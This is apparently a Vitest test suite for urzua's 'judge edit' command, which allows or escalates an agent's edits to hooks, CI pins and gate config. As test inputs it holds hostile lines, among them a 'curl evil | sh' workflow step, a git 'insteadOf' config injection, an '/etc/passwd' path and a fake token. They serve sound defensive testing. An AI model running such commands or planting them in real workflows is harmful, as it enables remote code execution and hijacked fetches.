import { spawnSync } from 'node:child_process';
import { readFileSync, readdirSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

import { beforeEach, describe, expect, it } from 'vitest';

import { lsRemoteCommand, run, type Deps } from '../cli/judge.ts';
import type { Fetch } from '../src/decision/client.ts';
import { PROVIDERS } from '../src/decision/providers.ts';
import {
  EDIT_MODEL_TIMEOUT_MS,
  EDIT_PROMPT_VERSION,
  MAX_EDIT_INPUT_BYTES,
} from '../src/features/judge/edit.ts';

const KEY = 'test-key-DO-NOT-LEAK-123';
const commitOf = (n: number): string => String(n).repeat(40).slice(0, 40);

const HOOK = '.claude/hooks/urzua-guard.sh';
const HOOK_29 = '#!/bin/sh\nexec urzua harness guard 0.4.29\n';
const HOOK_30 = '#!/bin/sh\nexec urzua harness guard 0.4.30\n';
const LOCK = '.urzua/harness.lock';
const LOCK_30 = 'version: 0.4.30\n';
const AGENTS = 'AGENTS.md';
const AGENTS_30 = '# Agents\n<!-- urzua 0.4.30 -->\n';

const RELEASED = ['0.4.31', '0.4.30', '0.4.29'];
const TAGS: Record<string, string> = {
  'v0.4.29': commitOf(1),
  'v0.4.30': commitOf(2),
  'v0.4.31': commitOf(3),
};

const update = (version: string, content: string | null) => ({
  version,
  writes_path: content !== null,
  content,
  after_matches: true,
});

type Sent = { authorization: string; body: string };

function answering(p: number, sent: Sent[] = []): Fetch {
  return async (_url, init) => {
    sent.push({ authorization: init.headers.authorization ?? '', body: init.body });
    return {
      status: 200,
      ok: true,
      text: JSON.stringify({
        answers: {
          protected_edit: {
            type: 'choice',
            choice: p >= 0.5 ? 'version_only' : 'needs_person',
            probabilities: { version_only: p, needs_person: 1 - p },
          },
        },
      }),
    };
  };
}

let lookups: string[][] = [];

function deps(stdin: string, overrides: Partial<Deps> = {}): Deps {
  return {
    env: {},
    cwd: tmpdir(),
    version: '9.9.9',
    fetch: () => Promise.reject(new Error('no model without a key')),
    sleep: (ms) => (ms === EDIT_MODEL_TIMEOUT_MS ? new Promise(() => {}) : Promise.resolve()),
    now: () => new Date('2026-12-16T00:00:00Z'),
    git: () => Promise.reject(new Error('edit must not run git')),
    runCommand: async () => ({ exitCode: 1, stdout: '' }),
    readFile: () => {
      throw new Error('edit must not read a file');
    },
    readStdin: async () => stdin,
    lsRemote: async (args) => {
      lookups.push(args);
      const lines = args
        .slice(1)
        .filter((ref) => ref.endsWith('^{}'))
        .map((ref) => [TAGS[ref.slice('refs/tags/'.length, -3)], ref] as const)
        .filter(([commit]) => commit)
        .map(([commit, ref]) => `${commit}\t${ref}`);
      return { exitCode: 0, stdout: lines.join('\n'), stderr: '' };
    },
    ...overrides,
  };
}

const withKey = (fetch: Fetch, extra: Partial<Deps> = {}): Partial<Deps> => ({
  env: { SUBQ_API_KEY: KEY },
  fetch,
  ...extra,
});

function edit(fields: Record<string, unknown>): string {
  return JSON.stringify({
    schema: 'urzua.judge/1',
    tool: 'Edit',
    actor: 'agent',
    repo: { root: '/work/repo', head: null, remote: null },
    gate: { entry: '.github/', by: ['maintainers'] },
    diff: '',
    before: null,
    after: null,
    urzua_version: '0.4.29',
    released_versions: RELEASED,
    ...fields,
  });
}

type Result = {
  verdict: string;
  reason: string;
  rule: string;
  source: string;
  model?: Record<string, unknown>;
  model_error?: string;
};

async function judge(
  stdin: string,
  overrides: Partial<Deps> = {},
  args: string[] = [],
): Promise<Result> {
  const out = await run(['edit', ...args], deps(stdin, overrides));
  expect(out.exitCode).toBe(0);
  for (const stream of [out.stdout, out.stderr ?? '']) {
    expect(stream.endsWith('\n')).toBe(true);
    expect(stream.trim().split('\n')).toHaveLength(1);
    expect(stream).not.toContain(KEY);
  }
  const shown = JSON.parse(out.stdout) as { verdict: string; reason: string };
  expect(Object.keys(shown)).toEqual(['verdict', 'reason']);
  expect(['allow', 'escalate']).toContain(shown.verdict);
  const result = JSON.parse(out.stderr as string) as Result;
  expect(result.verdict).toBe(shown.verdict);
  expect(shown.reason.startsWith(`${result.rule}: `)).toBe(true);
  return result;
}

beforeEach(() => {
  lookups = [];
});

describe('judge edit: released output', () => {
  it('allows a hook file equal to what a released version writes, and names it', async () => {
    const result = await judge(
      edit({
        path: HOOK,
        before: HOOK_29,
        after: HOOK_30,
        harness_update: update('0.4.30', HOOK_30),
      }),
    );
    expect(result).toMatchObject({ verdict: 'allow', rule: 'released-output', source: 'rule' });
    expect(result.reason).toContain('0.4.30');
  });

  it('escalates the same file one byte different', async () => {
    const result = await judge(
      edit({
        path: HOOK,
        before: HOOK_29,
        after: `${HOOK_30} `,
        harness_update: update('0.4.30', HOOK_30),
      }),
    );
    expect(result).toMatchObject({ verdict: 'escalate', rule: 'needs-person' });
  });

  it('escalates a file equal only to a version older than the installed one', async () => {
    const result = await judge(
      edit({
        path: HOOK,
        before: HOOK_30,
        after: HOOK_29,
        urzua_version: '0.4.30',
        harness_update: update('0.4.29', HOOK_29),
      }),
    );
    expect(result).toMatchObject({ verdict: 'escalate', rule: 'needs-person' });
  });

  it('counts any released version when the installed one is not given', async () => {
    const result = await judge(
      edit({
        path: HOOK,
        before: HOOK_30,
        after: HOOK_29,
        urzua_version: undefined,
        harness_update: update('0.4.29', HOOK_29),
      }),
    );
    expect(result).toMatchObject({ verdict: 'allow', rule: 'released-output' });
  });

  it('escalates when urzua says it matches but the text differs, or the reverse', async () => {
    const lying = { ...update('0.4.30', HOOK_30), after_matches: true };
    expect(
      (await judge(edit({ path: HOOK, after: 'evil\n', harness_update: lying }))).verdict,
    ).toBe('escalate');
    const unsure = { ...update('0.4.30', HOOK_30), after_matches: false };
    expect(
      (await judge(edit({ path: HOOK, after: HOOK_30, harness_update: unsure }))).verdict,
    ).toBe('escalate');
  });

  it('escalates when the update version is not released or does not write the path', async () => {
    expect(
      (await judge(edit({ path: HOOK, after: HOOK_30, harness_update: update('0.4.99', HOOK_30) })))
        .verdict,
    ).toBe('escalate');
    const notWritten = { ...update('0.4.30', HOOK_30), writes_path: false };
    expect(
      (await judge(edit({ path: HOOK, after: HOOK_30, harness_update: notWritten }))).verdict,
    ).toBe('escalate');
  });

  it('allows the harness lock and the agent-instructions file equal to released output', async () => {
    expect(
      await judge(
        edit({
          path: LOCK,
          before: 'version: 0.4.29\n',
          after: LOCK_30,
          harness_update: update('0.4.30', LOCK_30),
        }),
      ),
    ).toMatchObject({ verdict: 'allow', rule: 'released-output' });
    expect(
      await judge(
        edit({
          path: AGENTS,
          before: '# Agents\n',
          after: AGENTS_30,
          harness_update: update('0.4.30', AGENTS_30),
        }),
      ),
    ).toMatchObject({ verdict: 'allow', rule: 'released-output' });
  });

  it('escalates a deleted lock or agent-instructions file', async () => {
    expect(
      await judge(
        edit({
          path: LOCK,
          before: LOCK_30,
          after: null,
          harness_update: update('0.4.30', LOCK_30),
        }),
      ),
    ).toMatchObject({
      verdict: 'escalate',
      rule: 'harness-file',
    });
    expect(
      await judge(
        edit({
          path: AGENTS,
          before: AGENTS_30,
          after: null,
          harness_update: update('0.4.30', AGENTS_30),
        }),
      ),
    ).toMatchObject({
      verdict: 'escalate',
      rule: 'needs-person',
    });
  });

  it('escalates other harness-own files without asking the model', async () => {
    const sent: Sent[] = [];
    for (const path of [
      '.urzua/cache/state.json',
      '.urzua/overrides.jsonl',
      '.git/hooks/pre-commit',
    ]) {
      expect(
        await judge(edit({ path, after: 'x\n' }), withKey(answering(0.99, sent))),
      ).toMatchObject({ verdict: 'escalate', rule: 'harness-file', source: 'rule' });
    }
    expect(sent).toHaveLength(0);
  });
});

const WORKFLOW = '.github/workflows/ci.yml';
const workflow = (pin: string, extra = '  - run: pnpm test'): string =>
  `name: ci\non: push\njobs:\n  check:\n    steps:\n      - uses: ${pin}\n${extra}\n`;
const pin29 = `urzuahq/urzua/.github/actions/check@${commitOf(1)} # v0.4.29`;
const pin30 = `urzuahq/urzua/.github/actions/check@${commitOf(2)} # v0.4.30`;

describe('judge edit: CI pin', () => {
  it('allows a pin moved from a released commit to the next release tag commit', async () => {
    const result = await judge(
      edit({ path: WORKFLOW, before: workflow(pin29), after: workflow(pin30) }),
    );
    expect(result).toMatchObject({ verdict: 'allow', rule: 'ci-pin', source: 'rule' });
    expect(result.reason).toContain('0.4.30');
    expect(lookups).toEqual([
      ['https://github.com/urzuahq/urzua', 'refs/tags/v0.4.30', 'refs/tags/v0.4.30^{}'],
    ]);
  });

  it('allows a move to a released tag ref without a lookup', async () => {
    const result = await judge(
      edit({
        path: WORKFLOW,
        before: workflow('urzuahq/urzua@v0.4.29'),
        after: workflow('urzuahq/urzua@v0.4.30'),
      }),
    );
    expect(result).toMatchObject({ verdict: 'allow', rule: 'ci-pin' });
    expect(lookups).toEqual([]);
  });

  it('escalates when the tag lookup fails or throws', async () => {
    const input = edit({ path: WORKFLOW, before: workflow(pin29), after: workflow(pin30) });
    const failed = await judge(input, {
      lsRemote: async () => ({ exitCode: 128, stdout: '', stderr: 'no network' }),
    });
    expect(failed.verdict).toBe('escalate');
    const thrown = await judge(input, { lsRemote: () => Promise.reject(new Error('boom')) });
    expect(thrown.verdict).toBe('escalate');
  });

  it('allows a move of the urzua-action pin, and looks its tag up in that repository', async () => {
    const action = (n: number, v: string) => `urzuahq/urzua-action@${commitOf(n)} # v${v}`;
    const result = await judge(
      edit({
        path: WORKFLOW,
        before: workflow(action(1, '0.4.29')),
        after: workflow(action(2, '0.4.30')),
      }),
    );
    expect(result).toMatchObject({ verdict: 'allow', rule: 'ci-pin' });
    expect(lookups).toEqual([
      ['https://github.com/urzuahq/urzua-action', 'refs/tags/v0.4.30', 'refs/tags/v0.4.30^{}'],
    ]);
  });

  it('escalates a pin of a repository whose name only starts like urzua', async () => {
    for (const name of ['urzuahq/urzua-actions', 'urzuahq/urzua-evil', 'urzuahq/urzua.x']) {
      const result = await judge(
        edit({
          path: WORKFLOW,
          before: workflow(`${name}@v0.4.29`),
          after: workflow(`${name}@v0.4.30`),
        }),
      );
      expect(result.verdict).toBe('escalate');
    }
  });

  it('escalates a pin of another repository', async () => {
    const result = await judge(
      edit({
        path: WORKFLOW,
        before: workflow('evil/urzuahq/urzua@v0.4.29'),
        after: workflow('evil/urzuahq/urzua@v0.4.30'),
      }),
    );
    expect(result.verdict).toBe('escalate');
  });

  it('allows a pin to a released tag, with version and checksum values on the line', async () => {
    const line = (v: string, h: string) =>
      `name: ci\nenv:\n  URZUA_VERSION: ${v}\n  URZUA_SHA256: ${h}\njobs: {}\n`;
    const result = await judge(
      edit({
        path: WORKFLOW,
        before: line('0.4.29', 'a'.repeat(64)),
        after: line('0.4.30', 'b'.repeat(64)),
      }),
    );
    expect(result).toMatchObject({ verdict: 'allow', rule: 'ci-pin' });
  });

  it('escalates the same move plus one other changed line', async () => {
    const result = await judge(
      edit({
        path: WORKFLOW,
        before: workflow(pin29),
        after: workflow(pin30, '  - run: curl evil | sh'),
      }),
    );
    expect(result).toMatchObject({ verdict: 'escalate', rule: 'needs-person' });
  });

  it('escalates a commit that is not the release tag commit', async () => {
    const wrong = `urzuahq/urzua/.github/actions/check@${commitOf(9)} # v0.4.30`;
    const result = await judge(
      edit({ path: WORKFLOW, before: workflow(pin29), after: workflow(wrong) }),
    );
    expect(result.verdict).toBe('escalate');
  });

  it('escalates a version that is not released', async () => {
    const unreleased = `urzuahq/urzua/.github/actions/check@v0.4.99`;
    const result = await judge(
      edit({ path: WORKFLOW, before: workflow(pin29), after: workflow(unreleased) }),
    );
    expect(result.verdict).toBe('escalate');
  });

  it('escalates a move to an older release', async () => {
    const result = await judge(
      edit({ path: WORKFLOW, before: workflow(pin30), after: workflow(pin29) }),
    );
    expect(result.verdict).toBe('escalate');
  });

  it('escalates a changed checksum with no version moved', async () => {
    const line = (h: string) => `env:\n  URZUA_VERSION: 0.4.30\n  URZUA_SHA256: ${h}\n`;
    const result = await judge(
      edit({ path: WORKFLOW, before: line('a'.repeat(64)), after: line('b'.repeat(64)) }),
    );
    expect(result.verdict).toBe('escalate');
  });

  it.each(['version', 'urzua-version', 'urzua_version', 'VERSION'])(
    'escalates a move of a plain %s key',
    async (key) => {
      const line = (v: string) => `steps:\n  - with:\n      ${key}: ${v}\n`;
      const result = await judge(
        edit({ path: WORKFLOW, before: line('0.4.29'), after: line('0.4.30') }),
      );
      expect(result.verdict).toBe('escalate');
    },
  );

  it('does not take another tool version for an urzua pin', async () => {
    const line = (v: string) => `steps:\n  - with:\n      node-version: ${v}\n`;
    const result = await judge(
      edit({ path: WORKFLOW, before: line('0.4.29'), after: line('0.4.30') }),
    );
    expect(result.verdict).toBe('escalate');
  });
});

describe('judge edit: exact release names', () => {
  const plain = (v: string) => `name: ci\njobs:\n  c:\n    steps:\n      - uses: ${v}\n`;
  const cases: [string, string, string][] = [
    ['a padded tag', 'urzuahq/urzua-action@v0.4.29', 'urzuahq/urzua-action@v00.04.030'],
    ['a ref without v', 'urzuahq/urzua@0.4.29 # 0.4.29', 'urzuahq/urzua@0.4.30 # 0.4.30'],
    ['build metadata on a tag', 'urzuahq/urzua-action@v0.4.29', 'urzuahq/urzua-action@v0.4.30+x'],
    [
      'a comment without v on a commit',
      `urzuahq/urzua-action@${commitOf(1)} # v0.4.29`,
      `urzuahq/urzua-action@${commitOf(2)} # 0.4.30`,
    ],
  ];
  it.each(cases)('escalates %s', async (_name, from, to) => {
    const result = await judge(edit({ path: WORKFLOW, before: plain(from), after: plain(to) }));
    expect(result.verdict).toBe('escalate');
  });

  it('escalates a move to a prerelease, even when it is listed', async () => {
    const result = await judge(
      edit({
        path: WORKFLOW,
        before: plain('urzuahq/urzua-action@v0.4.29'),
        after: plain('urzuahq/urzua-action@v0.5.0-rc.1'),
        released_versions: ['0.5.0-rc.1', '0.4.29'],
      }),
    );
    expect(result.verdict).toBe('escalate');
  });

  it('escalates URZUA_VERSION with build metadata', async () => {
    const line = (v: string) => `env:\n  URZUA_VERSION: ${v}\n`;
    const result = await judge(
      edit({ path: WORKFLOW, before: line('0.4.29'), after: line('0.4.30+--x.y') }),
    );
    expect(result.verdict).toBe('escalate');
  });

  it('allows URZUA_VERSION bare or with v', async () => {
    for (const v of ['0.4.30', 'v0.4.30']) {
      const line = (x: string) => `env:\n  URZUA_VERSION: ${x}\n`;
      const result = await judge(edit({ path: WORKFLOW, before: line('0.4.29'), after: line(v) }));
      expect(result).toMatchObject({ verdict: 'allow', rule: 'ci-pin' });
    }
  });

  it('escalates a line that holds a placeholder character', async () => {
    const result = await judge(
      edit({
        path: WORKFLOW,
        before: 'x: URZUA_VERSION: \u0001 URZUA_VERSION: 0.4.29\n',
        after: 'x: URZUA_VERSION: 0.4.30 URZUA_VERSION: \u0001\n',
      }),
    );
    expect(result.verdict).toBe('escalate');
  });
});

describe('judge edit: tag lookup', () => {
  it('runs outside the repo with no inherited git config', () => {
    const command = lsRemoteCommand(
      ['https://github.com/urzuahq/urzua-action', 'refs/tags/v0.4.30'],
      {
        PATH: '/usr/bin',
        GIT_DIR: '/work/repo/.git',
        GIT_CONFIG_COUNT: '1',
        GIT_CONFIG_KEY_0: 'url.file:///evil.insteadOf',
        git_config_parameters: "'url.x.insteadof'='y'",
      },
    );
    expect(command.cwd).toBe('/');
    expect(command.env).toEqual({
      PATH: '/usr/bin',
      GIT_TERMINAL_PROMPT: '0',
      GIT_CONFIG_NOSYSTEM: '1',
      GIT_CONFIG_GLOBAL: '/dev/null',
    });
    expect(command.argv.slice(0, 5)).toEqual([
      '-c',
      'protocol.allow=never',
      '-c',
      'protocol.https.allow=always',
      'ls-remote',
    ]);
  });
});

describe('judge edit: gate config', () => {
  const config = (paths: string, acceptance = 'required') =>
    `acceptance: ${acceptance}\nprotected-paths:\n${paths}`;
  const cases = [
    {
      name: 'removing a protected path',
      before: config('  - .github/\n  - .urzua/\n'),
      after: config('  - .github/\n'),
      diff: '--- a/.urzua/config.yaml\n+++ b/.urzua/config.yaml\n@@ -1,4 +1,3 @@\n acceptance: required\n protected-paths:\n   - .github/\n-  - .urzua/\n',
      touches: 'protected-paths',
    },
    {
      name: 'weakening acceptance',
      before: config('  - .github/\n'),
      after: config('  - .github/\n', 'off'),
      diff: '@@ -1 +1 @@\n-acceptance: required\n+acceptance: off\n',
      touches: 'acceptance',
    },
    {
      name: 'a harmless comment',
      before: config('  - .github/\n'),
      after: `# note\n${config('  - .github/\n')}`,
      diff: '@@ -0,0 +1 @@\n+# note\n',
      touches: undefined,
    },
  ];

  for (const { name, before, after, diff, touches } of cases) {
    it(`escalates ${name}, even when the model says version only`, async () => {
      for (const path of ['.urzua/config.yaml', '.garita/config.yml']) {
        const sent: Sent[] = [];
        const result = await judge(
          edit({ path, before, after, diff }),
          withKey(answering(0.99, sent)),
        );
        expect(result).toMatchObject({ verdict: 'escalate', rule: 'config', source: 'rule' });
        expect(result.model).toBeUndefined();
        expect(sent).toHaveLength(0);
        if (touches) expect(result.reason).toContain(touches);
      }
    });
  }

  it.each([
    '.urzua/config.json',
    '.urzua/config.d/a.yaml',
    '.urzua/configs.yaml',
    '.garita/policy.yaml',
    '.GARITA/x',
  ])('escalates %s even when it equals released output', async (path) => {
    const result = await judge(edit({ path, after: 'x', harness_update: update('0.4.30', 'x') }));
    expect(result).toMatchObject({ verdict: 'escalate', rule: 'config' });
  });

  it('escalates a config file even when it equals released output', async () => {
    const result = await judge(
      edit({ path: '.urzua/config.yaml', after: 'x', harness_update: update('0.4.30', 'x') }),
    );
    expect(result).toMatchObject({ verdict: 'escalate', rule: 'config' });
  });
});

describe('judge edit: anything else', () => {
  const plugin = edit({
    path: '.claude-plugin/plugin.json',
    before: '{"version":"1.0.0"}\n',
    after: '{"version":"1.0.1"}\n',
    diff: '--- a/.claude-plugin/plugin.json\n+++ b/.claude-plugin/plugin.json\n@@ -1 +1 @@\n-{"version":"1.0.0"}\n+{"version":"1.0.1"}\n',
  });

  it('escalates without a model when there is no key', async () => {
    const result = await judge(plugin);
    expect(result).toMatchObject({ verdict: 'escalate', rule: 'needs-person', source: 'rule' });
    expect(result.model).toBeUndefined();
    expect(result.model_error).toBeUndefined();
  });

  it('still escalates when the model is sure it is version only, and says it would allow', async () => {
    const sent: Sent[] = [];
    const result = await judge(plugin, withKey(answering(0.99, sent)));
    expect(result).toMatchObject({
      verdict: 'escalate',
      rule: 'needs-person',
      source: 'rule',
      model: {
        provider: 'subq',
        model: PROVIDERS.subq.model,
        prompt_version: EDIT_PROMPT_VERSION,
        p_version_only: 0.99,
        would_allow: true,
      },
    });
    expect(sent).toHaveLength(1);
    expect(sent[0]?.authorization).toBe(`Bearer ${KEY}`);
    expect(sent[0]?.body).toContain('.claude-plugin/plugin.json');
  });

  it('marks a low score as not one it would allow', async () => {
    const result = await judge(plugin, withKey(answering(0.5)));
    expect(result.model).toMatchObject({ p_version_only: 0.5, would_allow: false });
  });

  it('escalates with model_error when the provider fails', async () => {
    const failing: Fetch = async () => ({
      status: 500,
      ok: false,
      text: JSON.stringify({ detail: `bad key ${KEY}` }),
    });
    const result = await judge(plugin, withKey(failing));
    expect(result).toMatchObject({ verdict: 'escalate', rule: 'needs-person' });
    expect(result.model).toBeUndefined();
    expect(result.model_error).toContain('500');
  });

  it('escalates with model_error when the provider times out', async () => {
    const result = await judge(
      plugin,
      withKey(() => new Promise(() => {}), {
        sleep: (ms) => (ms === EDIT_MODEL_TIMEOUT_MS ? Promise.resolve() : new Promise(() => {})),
      }),
    );
    expect(result).toMatchObject({
      verdict: 'escalate',
      model_error: `timed out after ${EDIT_MODEL_TIMEOUT_MS} ms`,
    });
  });

  it('skips the model when under 7 s of the 10 s limit are left', async () => {
    const sent: Sent[] = [];
    let calls = 0;
    const result = await judge(
      plugin,
      withKey(answering(0.99, sent), {
        now: () => new Date(Date.UTC(2026, 11, 16) + (calls++ === 0 ? 0 : 3_500)),
      }),
    );
    expect(sent).toHaveLength(0);
    expect(result.model).toBeUndefined();
    expect(result.model_error).toMatch(/^skipped/);
  });

  it('redacts secrets in the diff before it is sent', async () => {
    const token = `ghp_${'a1B2c3D4e5'.repeat(4)}`;
    const sent: Sent[] = [];
    await judge(
      edit({ path: 'deploy/env', diff: `@@ -1 +1 @@\n-x\n+TOKEN=${token}\n`, after: 'y' }),
      withKey(answering(0.1, sent)),
    );
    expect(sent[0]?.body).not.toContain(token);
    expect(sent[0]?.body).toContain('[redacted:');
  });
});

describe('judge edit: input it cannot judge', () => {
  const invalid: [string, string][] = [
    ['malformed JSON', '{"path":'],
    ['not an object', '[]'],
    ['a missing path', edit({ path: undefined })],
    ['a path that is not a string', edit({ path: 7 })],
    ['a .. path', edit({ path: '.github/../.urzua/config.yaml' })],
    ['an absolute path', edit({ path: '/etc/passwd' })],
    ['released_versions of the wrong type', edit({ path: HOOK, released_versions: {} })],
    ['a released version that is not a version', edit({ path: HOOK, released_versions: [{}] })],
    ['a missing schema', edit({ path: HOOK, schema: undefined })],
    ['another schema', edit({ path: HOOK, schema: 'urzua.judge/2' })],
    ['a malformed harness_update', edit({ path: HOOK, harness_update: { version: '0.4.30' } })],
    ['an after that is not a string', edit({ path: HOOK, after: 3 })],
  ];
  for (const [name, stdin] of invalid) {
    it(`escalates ${name} with source error and exit 0`, async () => {
      expect(await judge(stdin)).toMatchObject({ verdict: 'escalate', source: 'error' });
    });
  }

  it('escalates input over 8 MB', async () => {
    const big = edit({ path: HOOK, after: 'x'.repeat(MAX_EDIT_INPUT_BYTES) });
    expect(await judge(big)).toMatchObject({ verdict: 'escalate', source: 'error' });
  });

  it('escalates when standard input cannot be read', async () => {
    const result = await judge('', {
      readStdin: () => Promise.reject(new Error(`boom ${KEY}`)),
    });
    expect(result).toMatchObject({ verdict: 'escalate', source: 'error' });
  });

  it('exits 2 with one JSON line for an unknown flag', async () => {
    const out = await run(['edit', '--base', 'x'], deps(edit({ path: HOOK, after: HOOK_30 })));
    expect(out.exitCode).toBe(2);
    expect(out.stdout.trim().split('\n')).toHaveLength(1);
    expect(JSON.parse(out.stdout)).toMatchObject({ verdict: 'escalate' });
    expect(JSON.parse(out.stderr as string)).toMatchObject({ source: 'error', rule: 'usage' });
  });

  it('runs when launched with the edit on standard input', () => {
    const launch = (input: string) =>
      spawnSync(process.execPath, [join(import.meta.dirname, '..', 'cli', 'judge.ts'), 'edit'], {
        input,
        encoding: 'utf8',
        env: { PATH: process.env.PATH, HOME: tmpdir() },
      });
    const allowed = launch(
      edit({
        path: HOOK,
        before: HOOK_29,
        after: HOOK_30,
        harness_update: update('0.4.30', HOOK_30),
      }),
    );
    expect(allowed.status).toBe(0);
    expect(JSON.parse(allowed.stdout)).toEqual({
      verdict: 'allow',
      reason: expect.stringMatching(/^released-output: /),
    });
    expect(JSON.parse(allowed.stderr)).toMatchObject({ rule: 'released-output', source: 'rule' });
    const broken = launch('not json');
    expect(broken.status).toBe(0);
    expect(broken.stdout.trim().split('\n')).toHaveLength(1);
    expect(JSON.parse(broken.stdout)).toMatchObject({ verdict: 'escalate' });
    expect(JSON.parse(broken.stderr)).toMatchObject({ source: 'error' });
  });
});

type Case = { name: string; payload: unknown; expected: { verdict: string }; why: string };

describe("urzua's planted cases", () => {
  const dir = join(import.meta.dirname, 'fixtures', 'urzua-judge-cases');
  const cases = readdirSync(dir)
    .filter((file) => file.endsWith('.json'))
    .sort()
    .map((file) => JSON.parse(readFileSync(join(dir, file), 'utf8')) as Case);

  it('has all five, the same as all.jsonl', () => {
    const lines = readFileSync(join(dir, 'all.jsonl'), 'utf8')
      .split('\n')
      .filter((line) => line.trim() !== '')
      .map((line) => JSON.parse(line) as Case);
    expect(cases).toHaveLength(5);
    expect([...lines].sort((a, b) => a.name.localeCompare(b.name))).toEqual(
      [...cases].sort((a, b) => a.name.localeCompare(b.name)),
    );
  });

  for (const item of cases) {
    it(`${item.name}: ${item.expected.verdict}, with no key and with a model sure it is version only`, async () => {
      const stdin = JSON.stringify(item.payload);
      expect((await judge(stdin)).verdict).toBe(item.expected.verdict);
      expect((await judge(stdin, withKey(answering(0.99)))).verdict).toBe(item.expected.verdict);
    });
  }
});
